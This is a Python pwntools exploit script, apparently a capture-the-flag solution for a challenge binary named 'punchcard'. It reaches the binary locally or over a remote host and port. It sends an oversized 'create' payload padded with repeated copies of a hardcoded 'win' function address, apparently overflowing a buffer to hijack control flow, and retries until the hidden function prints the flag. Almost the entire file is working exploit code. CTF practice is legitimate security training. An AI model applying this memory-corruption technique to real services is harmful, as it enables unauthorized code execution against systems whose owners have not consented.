from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./punchcard"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def check():
    chall.interactive()
    exit()

FILENAME = "input"

def create_file(str_input, IBM=False):
    payload = b'create|'
    if IBM:
        payload += b'IBM SYSTEM 360'
    else:
        payload += b'STANDARD'
    payload += b'|'
    sl(payload + str_input)
    # chall.recvuntil(b'{"success":true,"punch_data":')
    # punch_data = chall.recvline().strip().decode()
    # with open(FILENAME, "w") as f:
    #     f.write(punch_data[:-1])

def read_file(file_input=b'', IBM=False):
    if file_input == b'':
        with open (FILENAME, "r") as f:
            file_input = f.read().encode()
    payload = b'read|'
    if IBM:
        payload += b'IBM SYSTEM 360'
    else:
        payload += b'STANDARD'
    payload += b'|'
    sl(payload + file_input)

def main():
    global chall
    #win: 0x402242
    payload = b'F' * 239
    payload += b'\x00' * 3 + p(0x402242) * 75
    payload += b'F' * 95
    payload += b'D' * 20
    payload += b'E' * 16
    payload += b'C'
    payload += b'2'
    while(True):
        create_file(payload, True)
        chall.recvuntil(b'}}')
        rest = chall.recvall(timeout=1).strip()     # the hidden function prints the flag behind the JSON
        if rest:
            print(rest.decode())
            break
        chall.close()
        chall = conn()

if __name__ == "__main__":
    main()
